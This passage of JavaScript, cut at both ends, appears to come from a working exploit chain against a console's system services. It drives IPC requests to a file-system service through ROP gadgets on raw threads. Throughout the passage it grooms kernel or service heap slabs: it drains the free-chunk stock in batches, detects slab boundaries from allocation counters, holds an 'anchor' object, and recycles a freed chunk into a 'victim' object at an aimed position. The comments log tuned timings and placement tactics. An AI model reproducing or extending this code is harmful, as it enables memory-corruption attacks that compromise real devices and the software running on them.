            const copiedRoot = cmifReply(pktBuf);
            const rootCopy = copiedRoot.result === 0 && copiedRoot.moves.length
                ? copiedRoot.moves[0] : 0;

            if (!rootCopy) {
                closeHandle(sessionHandle);
                closePendingGroups(pending, pktBuf);
                return {ok: false, error: "CopyFromCurrentDomain SFCO=" + hex(copiedRoot.result) +
                    " at group " + index};
            }

            pending.push({session: sessionHandle, root: rootObj, rootCopy: rootCopy});
        }

        /* Phase B: each group's own buffers, templates and worker -- the sends share nothing. */
        const waitBuf = allocPage(0x100);

        if (!waitBuf) {
            closePendingGroups(pending, pktBuf);
            return {ok: false, error: "the parallel frames could not allocate the wait word"};
        }

        for (const group of pending) {
            group.working = allocPage(PACKET_BYTES);
            group.templates = allocPage(PACKET_BYTES);
            group.results = allocPage(PACKET_BYTES);

            if (!group.working || !group.templates || !group.results) {
                closePendingGroups(pending, pktBuf);
                return {ok: false, error: "the parallel frames could not allocate their buffers"};
            }

            for (let index = 0; index < count; index++) {
                const slot = group.templates + BigInt(index * LIGHT_TEMPLATE_STRIDE);

                prepPacket(slot, 4, 12, [
                    [16, 1], [18, 0x10], [20, group.root],
                    [32, CMIF_MAGIC], [40, 1200]
                ]);
                write16(slot + 0x12n, 16n);
            }

            group.worker = makeBatchOpenWorker(group.working, group.templates, group.results,
                                               waveScheduling(scheduling, 0), count);
        }

        /* The aggregate bracket: one reading before the launches, one after the joins. */
        const before = readAllocationCounters(readerSession, pktBuf);

        if (before === null) {
            closePendingGroups(pending, pktBuf);
            return {ok: false, error: "allocation counters unavailable before the parallel opens"};
        }

        for (const group of pending) {
            group.launched = launchWaveWorker(group.worker, group.session);
        }

        let joinsFailed = 0;
        let incomplete = 0;

        for (const group of pending) {
            group.joined = Number(waitRawThread(group.launched.handle, 2000000000n, waitBuf)) >>> 0;

            if (group.joined !== 0) {
                joinsFailed++;
                continue;
            }

            closeRawThread(group.launched.handle);

            /* The slots are our own memory: a joined frame holds every reply it captured. */
            group.ids = [];
            group.failures = [];

            for (let index = 0; index < count; index++) {
                const slot = parseLightResult(group.results, index);

                if (slot.ok) {
                    group.ids.push(slot.object);
                } else if (group.failures.length < 4) {
                    group.failures.push("#" + index + ":sfco=" + hex(slot.result) +
                        ",id=" + hex(slot.object));
                }
            }

            if (group.ids.length !== count || group.failures.length !== 0) {
                incomplete++;
            }
        }

        const held = readAllocationCounters(readerSession, pktBuf);
        const allocationDelta = before !== null && held !== null ? before[5] - held[5] : null;
        const countersAvailable = before !== null && held !== null;
        const complete = joinsFailed === 0 && incomplete === 0;

        if (!complete || !countersAvailable) {
            closePendingGroups(pending, pktBuf);

            if (!complete && attempt < maxAttempts) {
                continue;
            }

            let error;

            if (joinsFailed > 0) {
                error = joinsFailed + " parallel frames did not join";
            } else if (incomplete > 0) {
                error = incomplete + " groups incomplete after the parallel opens";
            } else {
                error = "allocation counters unavailable";
            }

            return {ok: false, error, before, held, allocationDelta, attempts: attempt};
        }

        if (allocationDelta !== expectedAllocation) {
            closePendingGroups(pending, pktBuf);

            if (attempt < maxAttempts) {
                continue;
            }

            return {ok: false, error: "aggregate allocation delta=" + hex(allocationDelta) +
                " expected=" + hex(expectedAllocation) +
                " (" + order * count + " objects)",
            before, held, allocationDelta, attempts: attempt};
        }

        /* Phase D: wrap each validated group. A failed wrap closes everything and declines. */
        for (let index = 0; index < pending.length; index++) {
            const group = pending[index];

            prepPacket(pktBuf, 5, 8, [[16, CMIF_MAGIC], [24, 0], [32, 0]]);
            sendIPC(group.session, pktBuf);
            const wrapped = cmifReply(pktBuf);
            group.outer = wrapped.result === 0
                ? (Number(read32(pktBuf + BigInt(wrapped.data))) >>> 0) : 0;

            if (!group.outer) {
                for (let done = 0; done < index; done++) {
                    closeReservationGroup(pending[done], true, pktBuf);
                }

                for (let rest = index; rest < pending.length; rest++) {
                    closeUnwrappedReservationGroup(pending[rest].session, pending[rest].rootCopy,
                                                   pending[rest].ids, pktBuf);
                }

                return {ok: false, error: "group wrap SFCO=" + hex(wrapped.result) +
                    " at index " + index, attempts: attempt};
            }
        }

        const groups = [];

        for (const group of pending) {
            groups.push({ok: true, session: group.session, root: group.root,
                rootCopy: group.rootCopy, outer: group.outer, reserved: group.ids.length,
                failures: group.failures, before, held, allocationDelta, attempts: attempt});
        }

        return {ok: true, groups};
    }

    return {ok: false, error: "the parallel group frames exhausted their attempts"};
}

/*
 * The coarse phase of the entry drain: sixty-four light opens per native frame, one counter
 * sample per batch. The game's own boot aftermath frees class-51 chunks at a rate the
 * one-open-per-round-trip drain can barely outrun (measured 2026-12-08: a 445-light drain
 * ran 6.3 s and its floor cut it just as it caught the moving boundary), and the fork's own
 * answer is transport-level batching: hundreds of sends chained in one native exchange. The
 * commit already runs that shape, 56 writes in 16.6 ms, so the coarse phase reuses it. The
 * batch's aggregate delta also carries the boundary's signature: a batch that charged pages
 * beyond its sixty-four overheads crossed the cache's end, and the fine phase that follows
 * confirms it one light at a time. The phase stops at the tail it leaves for the fine phase,
 * at a failed slot, or at the boundary's signature.
 */
async function coarseDrainLights(arena, readerSession, packet, scheduling, fineFloorBytes, label = "Draining the residual stock") {
    const entries = [];
    const working = allocPage(PACKET_BYTES);
    const templates = allocPage(PACKET_BYTES);
    const results = allocPage(PACKET_BYTES);
    const waitBuf = allocPage(0x100);

    if (!working || !templates || !results || !waitBuf) {
        note("Draining the residual stock: could not allocate the buffers");
        return {entries, front: false};
    }

    buildLightTemplates(templates, arena.root);

    /*
     * The coarse's stop leaves the fine phase its tail: a batch only runs when the whole
     * batch plus the tail fits above the fine's floor, so the fine hunt never starts under
     * the floor. The budget that reaches the mix is ~1.07 MiB (the grooming's real cost is
     * ~2.65 MiB, the hold is most of it), so at this budget the coarse phase is one batch
     * at best. The first restructured boot lost the phase to a silent decline: the break
     * was correct, the silence was not, so the decline now says so.
     */
    const worker = makeBatchOpenWorker(working, templates, results,
                                       waveScheduling(scheduling, 0), COARSE_BATCH_LIGHTS);
    const floorBytes = fineFloorBytes + COARSE_TAIL_BYTES;
    let declined = true;
    let front = false;

    for (let batch = 0; batch < 16; batch++) {
        const before = sampleFree(readerSession, packet);

        if (!before.ok ||
            before.free - COARSE_BATCH_LIGHTS * LIGHT_BYTES_ESTIMATE < floorBytes) {
            if (declined) {
                note(label + ": the budget leaves no batch above the fine floor, free=" +
                    (before.ok ? hex(before.free) : "read-error") +
                    " floor=" + hex(floorBytes));
            }

            break;
        }

        declined = false;

        const launched = launchWaveWorker(worker, arena.session);
        const joined = Number(waitRawThread(launched.handle, 2000000000n, waitBuf)) >>> 0;

        if (joined !== 0) {
            note(label + ": batch " + batch + " did not join, rc=" + hex(joined));
            break;
        }

        closeRawThread(launched.handle);

        let opened = 0;
        let logged = 0;

        for (let index = 0; index < COARSE_BATCH_LIGHTS; index++) {
            const reply = parseLightResult(results, index);

            if (reply.ok) {
                entries.push({session: arena.session, object: reply.object});
                opened++;
            } else if (logged < 3) {
                note(label + ": slot " + index + " failed, result=0x" + reply.result.toString(16));
                logged++;
            }
        }

        const after = sampleFree(readerSession, packet);
        const delta = before.ok && after.ok ? before.free - after.free : null;

        note(label + ": batch " + batch + " opened=" + opened + "/" + COARSE_BATCH_LIGHTS +
            " free=" + (after.ok ? hex(after.free) : "read-error") +
            " delta=" + (delta === null ? "?" : hex(delta)));

        if (opened < COARSE_BATCH_LIGHTS) {
            note(label + ": batch " + batch + " failed a slot, the coarse phase stops here");
            break;
        }

        if (delta !== null &&
            delta >= COARSE_BATCH_LIGHTS * LIGHT_BYTES_ESTIMATE + 0x4000) {
            note(label + ": batch " + batch + " charged pages inside itself, the boundary is " +
                "crossed, the fine phase takes the confirmation");
            front = true;
            break;
        }
    }

    return {entries, front};
}

/*
 * The fixed-count batched light opens: the hold's bulk and any other volume the pipeline
 * must open at the transport's rate instead of the one-open-per-round-trip JS rate. The
 * hold's bulk measured 4.77 s for 341 lights (2026-12-08 16:50, half the pipeline's whole
 * duration, every second worth ~10 chunks of game refill), and the same frames bring it to
 * a fraction of a second. A failed slot stops the batch and returns what opened, the same
 * contract the JS loop it replaces had.
 */
async function batchOpenLights(arena, count, scheduling) {
    const entries = [];
    const working = allocPage(PACKET_BYTES);
    const templates = allocPage(PACKET_BYTES);
    const results = allocPage(PACKET_BYTES);
    const waitBuf = allocPage(0x100);

    if (!working || !templates || !results || !waitBuf) {
        note("Batching the hold's lights: could not allocate the buffers");
        return entries;
    }

    buildLightTemplates(templates, arena.root);

    let opened = 0;
    let logged = 0;

    while (opened < count) {
        const batchCount = Math.min(COARSE_BATCH_LIGHTS, count - opened);
        const worker = makeBatchOpenWorker(working, templates, results,
                                           waveScheduling(scheduling, 0), batchCount);

        const launched = launchWaveWorker(worker, arena.session);
        const joined = Number(waitRawThread(launched.handle, 2000000000n, waitBuf)) >>> 0;

        if (joined !== 0) {
            note("Batching the hold's lights: the frame did not join at opened=" + opened + ", rc=" + hex(joined));
            break;
        }

        closeRawThread(launched.handle);

        let failed = false;

        for (let index = 0; index < batchCount; index++) {
            const reply = parseLightResult(results, index);

            if (!reply.ok) {
                if (logged < 3) {
                    note("Batching the hold's lights: slot " + index + " failed at opened=" + opened +
                        " result=0x" + reply.result.toString(16));
                    logged++;
                }

                failed = true;
                break;
            }

            entries.push({session: arena.session, object: reply.object});
            opened++;
        }

        if (failed) {
            break;
        }
    }

    return entries;
}

function saturateSpanClass(readerSession, packet, arena, label, floorBytes, maxLights, withAnchor = true) {
    const entries = [];
    const counts = {cached: 0, between: 0, unknown: 0};
    let boundary = null;
    let startFree = null;
    let lastFree = null;
    let stoppedAtFloor = false;

    while (!boundary && entries.length < maxLights) {
        const before = sampleFree(readerSession, packet);

        if (startFree === null && before.ok) {
            startFree = before.free;
        }

        if (before.ok && before.free - LIGHT_BYTES_ESTIMATE < floorBytes) {
            stoppedAtFloor = true;
            note(label + ": stopping at the free floor, free=" +
                hex(before.free) + " floor=" + hex(floorBytes));
            break;
        }

        const opened = openDomainCommand(arena.session, arena.root, LIGHT_CMD, packet);

        if (!opened.ok) {
            note(label + ": open " + entries.length + " FAILED, result=" +
                hex(opened.result) + " transport=" + hex(opened.transport));
            break;
        }

        const after = sampleFree(readerSession, packet);
        const delta = before.ok && after.ok ? before.free - after.free : null;
        const cost = classifyTargetCost(delta, LIGHT_BYTES_ESTIMATE);

        if (after.ok) {
            lastFree = after.free;
        }

        if (cost === "cached") {
            counts.cached++;
        } else if (cost === "between") {
            counts.between++;
        } else if (cost !== "front") {
            counts.unknown++;
        }

        /*
         * Only the interesting serves get a line: a cached serve is the common case (the
         * stock's bulk, hundreds per run) and drowns the front and the between readings the
         * placement actually turns on. The counts still reach the step summaries.
         */
        if (cost !== "cached") {
            note(label + ": open " + entries.length + " delta=" +
                (delta === null ? "?" : signedHex(delta)) + " -- " + describeServeCost(cost));
        }

        const light = {session: arena.session, object: opened.object};

        if (cost === "front") {
            boundary = light;
        } else {
            entries.push(light);
        }
    }

    /*
     * The window's own reading, in the same shape for every run: where it started, how many
     * serves of each kind it paid, where the front came (or that it did not), and where it
     * ended. A cached serve costs one light's worth of counter, so `cached` is the free-chunk
     * population the window faced -- the number the placement turns on, and the one no counter
     * exposes. Read it across runs to see whether the window is bimodal (a threshold to cross)
     * or continuous (a variable nobody measures).
     */
    note(label + ": window start=" + (startFree === null ? "?" : hex(startFree)) +
        " lights=" + (entries.length + (boundary ? 1 : 0)) +
        " cached=" + counts.cached +
        " between=" + counts.between +
        (counts.unknown > 0 ? " unknown=" + counts.unknown : "") +
        (boundary ? " front@" + entries.length : " no-front") +
        (stoppedAtFloor ? " floor" : "") +
        " end=" + (lastFree === null ? "?" : hex(lastFree)));

    /*
     * The anchor: one more light, opened the instant the boundary is found, while the
     * boundary's fresh slab is still the class list's head. The boundary's chunk is the
     * first of a slab that holds nothing else yet, and closing it would take the slab's
     * used count to zero and return its three pages to the buddy before the victim could
     * recycle the chunk -- the synchronous return at used == 0 (T129). The anchor holds
     * the slab's second chunk, so the boundary's close leaves used at one and the slab,
     * with the boundary's chunk on its free stack, stays the head the victim's open
     * serves. Without the anchor the recycle is impossible: the 14:46 victim's negative
     * delta was the slab's pages returning, not a recycle.
     */
    let anchor = null;

    if (boundary && !withAnchor) {
        note(label + ": no anchor, the boundary's slab is left to dissolve for the re-carve");
    } else if (boundary) {
        const anchorBefore = sampleFree(readerSession, packet);
        const opened = openDomainCommand(arena.session, arena.root, LIGHT_CMD, packet);
        const anchorAfter = sampleFree(readerSession, packet);

        if (opened.ok) {
            anchor = {session: arena.session, object: opened.object};
            note(label + ": the anchor is open" + (EARLY_RETURN_RECARVE
                ? ", it holds the boundary's slab's free chunks for the frame"
                : ", the boundary's slab survives its close") +
                " delta=" + (anchorBefore.ok && anchorAfter.ok
                ? signedHex(anchorAfter.free - anchorBefore.free) : "?"));
        } else {
            note("PIPELINE: " + label + " anchor failed result=" + hex(opened.result) +
                " transport=" + hex(opened.transport));
            boundary = null;
        }
    }

    return {entries, boundary, anchor, startFree};
}

/*
 * The victim, by recycle. The spawn took P before the mix, so the boundary light's fresh
 * slab starts exactly at P + 0x1000 and its first chunk -- the boundary's own -- is the
 * position the aim writes into. The dust cover (VICTIM_HANDOFF_SETTLE_MS) makes the fill's
 * transients land under the head first, then the close pushes the boundary's chunk onto the
 * slab's free stack, the anchor keeps the slab alive, and the victim's open, the next class-51
 * allocation, takes the chunk back: the LIFO serves whoever freed last, and after the cover
 * that is the boundary, not a transient. The direct open that replaced this mechanism took
 * the slab's second chunk instead, 0x600 past the aim, and had no defence against a
 * refill landing between the boundary and the victim (measured 2026-12-08 16:43: the game
 * repainted ~100 chunks across the pipeline's eight seconds and the mix's budget never
 * reached the boundary). The delta is forensics, not a verdict: the open's window carries
 * the boundary's lazy overhead return, so a small positive reading is the recycle's
 * shape and a page-sized one means the slab went back to the buddy.
 */
/*
 * The span-inventory measurement. Each light is sampled before and after its open so the
 * serve is classified like the mix does; the first front closes the loop and everything is
 * released in reverse order, which puts the consumed chunks back on the free stack. The
 * returned count is the inventory the mix would face if it ran from this exact state.
 */
function probeSpanInventory(label, readerSession, packet, arena, cap) {
    const lights = [];
    let fronts = 0;

    for (let i = 0; i < cap && fronts === 0; i++) {
        const before = sampleFree(readerSession, packet);

        if (before.ok && before.free - LIGHT_BYTES_ESTIMATE < MIX_FINE_FLOOR_BYTES) {
            note("PIPELINE: probe " + label + " hit the free floor at " + i +
                " lights, free=" + hex(before.free));
            break;
        }

        const opened = openDomainCommand(arena.session, arena.root, LIGHT_CMD, packet);

        if (!opened.ok) {
            note("PIPELINE: probe " + label + " open failed result=" + hex(opened.result));
            break;
        }

        const after = sampleFree(readerSession, packet);
        const delta = before.ok && after.ok ? before.free - after.free : null;
        const cost = classifyTargetCost(delta, LIGHT_BYTES_ESTIMATE);

        if (cost === "front") {
            fronts = fronts + 1;
        }

        lights.push({session: arena.session, object: opened.object});
    }

    for (let i = lights.length - 1; i >= 0; i--) {
        closeDomainObjectNow(lights[i].session, lights[i].object, packet);
    }

    note("probe " + label + ": inventory=" + (fronts > 0 ? lights.length - 1 : lights.length) +
        (fronts > 0 ? " front@cap" : (lights.length >= cap ? " cap" : " bottom")) +
        " closed=" + lights.length);

    return lights.length;
}

/*
 * The victim handoff's steps: the boundary's close (first take only), then the open that takes
 * its chunk back. Both sends carry the arena's handle, so the two requests leave the raw thread
 * back to back and no payload round trip sits between them -- that gap is where the faucet's
 * deposit lands on the freed head. The close's transport is the frame's own step result; only
 * the open's reply needs a capture.
 */
function victimHandoffSteps(working, closeTemplates, openTemplate, results, closeFirst, withOpen = true) {
    const steps = [];
    const sends = [];
    const closeSends = [];

    if (closeFirst) {
        for (const closeTemplate of closeTemplates) {
            steps.push({fn: GADGET_MEMCPY,
                args: [working, closeTemplate, BigInt(LIGHT_TEMPLATE_STRIDE), 0n]});
            sends.push(steps.length);
            closeSends.push(steps.length);
            steps.push(waveSend(working));
        }
    }

    let openSend = 0;

    if (withOpen) {
        steps.push({fn: GADGET_MEMCPY,
            args: [working, openTemplate, BigInt(LIGHT_TEMPLATE_STRIDE), 0n]});
        sends.push(steps.length);
        openSend = steps.length;
        steps.push(waveSend(working));
        steps.push({fn: GADGET_MEMCPY,
            args: [results, working + BigInt(DOMAIN_OBJECT), 8n, 0n]});
        steps.push({fn: GADGET_MEMCPY,
            args: [results + 8n, working + BigInt(DOMAIN_RESULT), 8n, 0n]});
    }

    return {steps, sends, closeSends, openSend};
}

/*
 * The handoff needs the borrowed scheduling and five pages; any missing piece sends the caller
 * back to the JS close+open.
 */
function handoffBuffersReady(scheduling, buffers) {
    return Boolean(scheduling) && buffers.every(Boolean);
}

/*
 * Both handoff workers, built before the close so their pages and memsets stay out of the gap
 * they exist to shorten. Returns null when the scheduling walk fails or a page does not
 * allocate, and nameVictim then falls back to the JS close+open.
 */
function makeVictimHandoffWorkers(arena, boundaryObjectId, anchorObjectId, command) {
    const scheduling = borrowThreadScheduling();
    const closeTemplate = allocPage(LIGHT_TEMPLATE_STRIDE);
    const anchorTemplate = anchorObjectId ? allocPage(LIGHT_TEMPLATE_STRIDE) : 0;
    const openTemplate = allocPage(LIGHT_TEMPLATE_STRIDE);
    const working = allocPage(PACKET_BYTES);
    const results = allocPage(0x20);
    const waitBuf = allocPage(0x100);
    const buffers = [closeTemplate, openTemplate, working, results, waitBuf];

    if (anchorTemplate) {
        buffers.push(anchorTemplate);
    }

    if (!handoffBuffersReady(scheduling, buffers)) {
        return null;
    }

    writeDomainRequestHeader(closeTemplate, boundaryObjectId);

    const closeTemplates = [closeTemplate];

    if (anchorTemplate) {
        writeDomainRequestHeader(anchorTemplate, anchorObjectId);
        closeTemplates.push(anchorTemplate);
    }

    buildDomainOpenTemplate(openTemplate, arena.root, command);
    call_rop(GADGET_MEMSET, results, 0n, 0x20n);

    const closeOpen = victimHandoffSteps(working, closeTemplates, openTemplate, results, true);
    const openOnly = victimHandoffSteps(working, closeTemplates, openTemplate, results, false);
    const closeOnly = victimHandoffSteps(working, closeTemplates, openTemplate, results, true, false);

    return {
        closeOpen: makeWaveWorker(closeOpen.steps, closeOpen.sends, waveScheduling(scheduling, 0)),
        openOnly: makeWaveWorker(openOnly.steps, openOnly.sends, waveScheduling(scheduling, 0)),
        closeOnly: makeWaveWorker(closeOnly.steps, closeOnly.sends, waveScheduling(scheduling, 0)),
        closeSends: closeOpen.closeSends,
        openSend: closeOpen.openSend,
        openOnlySend: openOnly.openSend,
        results,
        waitBuf
    };
}

/*
 * One take in the frame: launch, join, then read the open's reply and the close's transport.
 * A frame that never joined reports a failure without reading the results page, so a take can
 * never mistake a stale id for a recycled chunk.
 *
 * The step indices are the frame's own: close+open is MCPY, SEND(close), MCPY, SEND(open),
 * MCPY, MCPY, and open-only drops the first two. Reading index 0 would read a MEMCPY's return
 * (a destination pointer), which is how this log printed a bogus transport once.
 */
function takeVictimInFrame(handoff, closeFirst, arena) {
    const worker = closeFirst ? handoff.closeOpen : handoff.openOnly;
    const openIndex = closeFirst ? handoff.openSend : handoff.openOnlySend;
    const launched = launchWaveWorker(worker, arena.session);
    const joined = Number(waitRawThread(launched.handle, 2000000000n, handoff.waitBuf)) >>> 0;

    if (joined !== 0) {
        note("Taking the victim back: the handoff frame did not join, rc=" + hex(joined));
        return {ok: false, object: 0, result: 0xFFFFFFFF, transport: 0};
    }

    closeRawThread(launched.handle);

    const reply = parseLightResult(handoff.results, 0);
    const transport = Number(readFrameResult(worker.frame, openIndex)) >>> 0;

    if (closeFirst) {
        for (const closeIndex of handoff.closeSends) {
            const closeTransport = Number(readFrameResult(worker.frame, closeIndex)) >>> 0;

            if (closeTransport !== 0) {
                note("Taking the victim back: a close answered transport=" + hex(closeTransport));
            }
        }
    }

    return {ok: reply.ok, object: reply.object, result: reply.result, transport};
}

function runVictimCloseFrame(handoff, arena) {
    const launched = launchWaveWorker(handoff.closeOnly, arena.session);
    const joined = Number(waitRawThread(launched.handle, 2000000000n, handoff.waitBuf)) >>> 0;

    if (joined !== 0) {
        note("Probing the recarve: the close frame did not join, rc=" + hex(joined));
        return {ok: false, transports: []};
    }

    closeRawThread(launched.handle);

    const transports = handoff.closeSends.map(index =>
        Number(readFrameResult(handoff.closeOnly.frame, index)) >>> 0);

    return {ok: transports.every(transport => transport === 0), transports};
}

async function nameVictim(readerSession, packet, arena, boundaryLight, anchorLight = null) {
    /*
     * The dust cover: the fill's transients land on the head only once, and this pause makes
     * them land BEFORE the boundary's free instead of between it and the victim. The close
     * then re-tops the LIFO, and the victim's K-array takes the boundary's chunk back.
     *
     * The return-recarve wants the opposite: the slab must still be empty at the close, so
     * a faucet deposit would keep `used` above zero and fall back to the chunk recycle. No
     * pause, and one take only: a second, open-only take would be a cached open whose
     * negative delta proves nothing about the slab.
     */
    const settleMs = EARLY_RETURN_RECARVE ? 0 : VICTIM_HANDOFF_SETTLE_MS;

    if (settleMs > 0) {
        await waitMs(settleMs);
    }

    /* Built before the close: the frames' pages and memsets must not land in the gap they exist
     * to shorten. A null handoff means the scheduling walk failed, and the JS close+open below
     * keeps the old behaviour. */
    const handoff = makeVictimHandoffWorkers(arena, boundaryLight.object,
                                             anchorLight ? anchorLight.object : 0, HEAVY_CMD);

    if (!handoff) {
        closeDomainObjectNow(boundaryLight.session, boundaryLight.object, packet);

        if (anchorLight) {
            closeDomainObjectNow(anchorLight.session, anchorLight.object, packet);
        }
    }

    /* The take loop: each open reads the head's top, and the reading's band is the verdict.
     * A take outside the clean band caught the faucet's deposit -- it landed on top of
     * chunk 0 after the close, in the IPC gap the cover cannot cover. The failed take's
     * close is deferred: it does not touch the head, so chunk 0 is still the top underneath
     * and the next take gets it. A fresh reading (0x8100) says chunk 0 never landed at all:
     * every take carves, the loop gives up, and the pass-level retry re-derives the span. */
    let victim = null;
    let delta = null;
    const takeAttempts = EARLY_RETURN_RECARVE ? 1 : VICTIM_TAKE_ATTEMPTS;

    for (let take = 1; take <= takeAttempts; take++) {
        const before = sampleFree(readerSession, packet);
        const probe = EARLY_RETURN_RECARVE && RECARVE_PROBE && handoff && take === 1;
        let opened;
        let after = null;

        /* The close does not move the arena's free counter, so sampling before the frame reads
         * the same baseline the JS path took between the close and the open. */
        if (probe) {
            const closeFrame = runVictimCloseFrame(handoff, arena);
            const afterCloses = sampleFree(readerSession, packet);

            opened = takeVictimInFrame(handoff, false, arena);
            after = sampleFree(readerSession, packet);

            note("Probing the recarve: close=" + (before.ok && afterCloses.ok
                ? signedHex(afterCloses.free - before.free) : "?") +
                " open=" + (afterCloses.ok && after.ok
                ? signedHex(after.free - afterCloses.free) : "?") +
                " total=" + (before.ok && after.ok
                ? signedHex(after.free - before.free) : "?") +
                " closeTransports=" + closeFrame.transports.map(hex).join(","));
        } else if (handoff) {
            opened = takeVictimInFrame(handoff, take === 1, arena);
        } else {
            opened = openDomainCommand(arena.session, arena.root, HEAVY_CMD, packet);
        }

        if (!opened.ok) {
            note("Taking the victim back: the open failed, result=" + hex(opened.result) +
                " transport=" + hex(opened.transport));
            return {ok: false, entry: null, delta: null};
        }

        if (!after) {
            after = sampleFree(readerSession, packet);
        }

        const takeDelta = before.ok && after.ok ? after.free - before.free : null;
        const recycled = takeDelta !== null && takeDelta > 0 && takeDelta < RECARVE_TAKE_FLOOR;
        const recarved = takeDelta !== null &&
            takeDelta > RECARVE_TAKE_FLOOR && takeDelta < RECARVE_TAKE_CEILING;
        const accepted = EARLY_RETURN_RECARVE ? recarved : recycled;

        note("Taking the victim back: take " + take + " delta=" +
            (takeDelta === null ? "?" : signedHex(takeDelta)) +
            " mode=" + (EARLY_RETURN_RECARVE ? "recarve" : "recycle") +
            " recycled=" + (recycled ? "yes" : "no") +
            " recarved=" + (recarved ? "yes" : "no"));

        if (accepted) {
            victim = {session: arena.session, object: opened.object};
            delta = takeDelta;
            break;
        }

        closeDomainObjectNow(arena.session, opened.object, packet);
    }

    if (!victim) {
        return {ok: true, entry: null, delta};
    }

    return {ok: true, entry: victim, delta};
}

function hex(value) {
    return "0x" + Number(value).toString(16);
}

function failure(stage, detail) {
    return {ok: false, stage, detail};
}

/*
 * The fork's own accounting gate tolerates two transients, 0x70 and 0xB0, around
 * the expected byte count. They come from the measuring request itself, so an
 * exact match is not required to call a page a page.
 */
function parseCounterReply(packet) {
    const reply = cmifReply(packet);

    if (reply.result !== 0) {
        return failure("result", "result=" + hex(reply.result));
    }

    const start = Number(reply.data);

    if (!Number.isInteger(start) || start < DOMAIN_HEADER ||
        start + COUNTER_BYTES > PACKET_BYTES) {
        return failure("bounds", "result range " + hex(start) + ".." +
            hex(start + COUNTER_BYTES) + " outside the packet");
    }

    const counters = [];

    for (let index = 0; index < COUNTER_COUNT; index++) {
        counters.push(Number(read64(packet + BigInt(start + index * 8))));
    }

    return {ok: true, counters, start, free: counters[FREE_COUNTER_INDEX]};
}

/*
 * One cmd 1009 request per sample. The command clears its report counters, so issuing it
 * twice would throw away the low-water interval being measured.
 */
/*
 * The settled free level: poll until two consecutive samples agree, bounded, and never refuse.
 *
 * cmd 1009 answers with the minimum free since the previous read, so one sample is the deepest
 * point of the interval before it and a `before/after` pair mixes two intervals' minima. Two
 * identical samples are the only reading that is the level itself. The fork settles and then
 * rejects a heap that moves; we settle and only refuse to read: an unsettled bracket reports
 * `unread`, because a live host may never calm and a quiet counter is a property of the run,
 * not a licence to demand a canonical entry.
 */
async function settleFree(readerSession, packet) {
    const readings = [];

    for (let poll = 0; poll < SETTLE_MAX_POLLS; poll++) {
        if (poll > 0) {
            await waitMs(SETTLE_POLL_MS);
        }

        const sample = sampleFree(readerSession, packet);

        if (!sample.ok) {
            return {ok: false, reason: "read", detail: sample.detail, readings, polls: poll + 1};
        }

        readings.push(sample.free);

        const settled = settledLevel(readings);

        if (settled.ok) {
            return {...settled, readings};
        }
    }

    return {ok: false, reason: "unsettled", readings, polls: readings.length};
}

/*
 * One settled bracket around an operation. The operation itself runs between the two levels,
 * so its cost is the only thing the pair can see.
 */
async function settleBracket(readerSession, packet, operation) {
    const before = await settleFree(readerSession, packet);
    const result = await operation();
    const after = await settleFree(readerSession, packet);
    const bytes = before.ok && after.ok ? before.free - after.free : null;

    return {before, after, result, bytes};
}

function describeSettle(settled) {
    if (settled.ok) {
        return "polls=" + settled.polls + " moved=" + settled.moved;
    }

    return settled.reason + " polls=" + settled.polls;
}

function settledSample(settled) {
    if (settled.ok) {
        return {ok: true, free: settled.free};
    }

    return failure("settle", settled.reason);
}

function describeSettledBytes(bytes, expected) {
    if (bytes === null) {
        return "unread";
    }

    return hex(bytes) + (bytes === expected ? " exact" : " expected=" + hex(expected) + " MISMATCH");
}

/*
 * The pin's page claim, now that the bracket settles. A settled 0x1000 is a page carved for the
 * 128 anchors. 0xfe0 is 127 slots of a slab that already had a page's worth free, so the
 * reservation is not the single full page the aim assumes. Anything else, or an unsettled
 * bracket, is a reading we do not interpret.
 */
/*
 * A class-2 population spread over as many arenas as its object count needs: a session refuses
 * the 500th object, so BULK_OBJECT_LIMIT is the safe load per arena. The returned arenas are the
 * caller's, and closing one is the whole release.
 */
/* One fsp-srv session costs 0x1C0 of heap (ALLOC-65), and the populations open several. */
const SESSION_BYTES = 0x1C0;

async function openPopulation(packet, count, label) {
    const arenas = [];
    const batches = [];
    let opened = 0;

    while (opened < count) {
        const batch = Math.min(BULK_OBJECT_LIMIT, count - opened);
        const arena = createArena(packet);

        if (!arena) {
            return {ok: false, detail: label + ": arena " + arenas.length + " failed",
                arenas, batches, count: opened};
        }

        arenas.push(arena);

        const burst = openBurst(arena, packet, batch);

        if (!burst.ok) {
            return {ok: false, detail: label + ": " + burst.detail, arenas, batches, count: opened};
        }

        batches.push({arena, objects: burst.objects});
        opened += batch;
    }

    return {ok: true, arenas, batches, count: opened};
}

/*
 * The cmd-1200 population: 59 objects (a three-page slab) per group, batched 480 objects to an
 * arena. One session carries eight groups, so twenty groups cost three arenas where the class-2
 * route would have spent twenty-six.
 */
async function openGroups(packet, groups) {
    const arenas = [];
    const objects = [];
    let opened = 0;
    const total = groups * 59;

    while (opened < total) {
        const batch = Math.min(BULK_OBJECT_LIMIT, total - opened);
        const arena = createArena(packet);

        if (!arena) {
            return {ok: false, arenas, objects, detail: "group arena " + arenas.length + " failed"};
        }

        arenas.push(arena);

        const burst = openCommandBurst(arena, packet, batch, GROUP_CMD);

        if (!burst.ok) {
            return {ok: false, arenas, objects, detail: "group burst: " + burst.detail};
        }

        objects.push(...burst.objects);
        opened += batch;
    }

    return {ok: true, arenas, objects};
}

function closePopulation(population) {
    for (const arena of population) {
        closeHandle(arena.session);
        liveSessions--;
    }
}

/*
 * The gap and the pressure, in the fork's order (PLACE-27). Each step is a settled bracket, so
 * the log carries what it actually cost:
 *
 *   gap burst    (GAP_PAGES * 128 + GAP_EDGE) * 0x20 -- every object is a chunk, so the amount
 *                is chunk-level and a shortfall is chunks taken from holes already there
 *   pressure     40 pages of chunks, kept alive: the competitor count the best-fit rule sees
 *   gap close    a settled delta of 0 would mean the pages parked instead of returning: the
 *                deferred return only materialises them on a page demand
 *   fence        33 chunks, and a page demand, which is what materialises the parked pages
 *
 * The gap's burst stays held through the pressure and the groups on purpose. Closed first, its
 * pages are a short extent like any other and the pressure eats them (measured 2026-12-10: the
 * pressure drained 41 pages, the fence then took a page from elsewhere, and the span carved
 * away from P). The close runs right before the fence, so the run it leaves is the one the
 * fence's page demand materialises, and no page demand sits between them.
 *
 * The gap's burst arenas go back as soon as their objects are closed; only the fence and the
 * pressure stay, and the caller owns every arena in `live`.
 */
async function buildGapAndPressure(readerSession, packet, step) {
    const gapObjects = GAP_PAGES * PAGE_OBJECTS + GAP_EDGE;
    const pressureObjects = PRESSURE_PAGES * PAGE_OBJECTS;
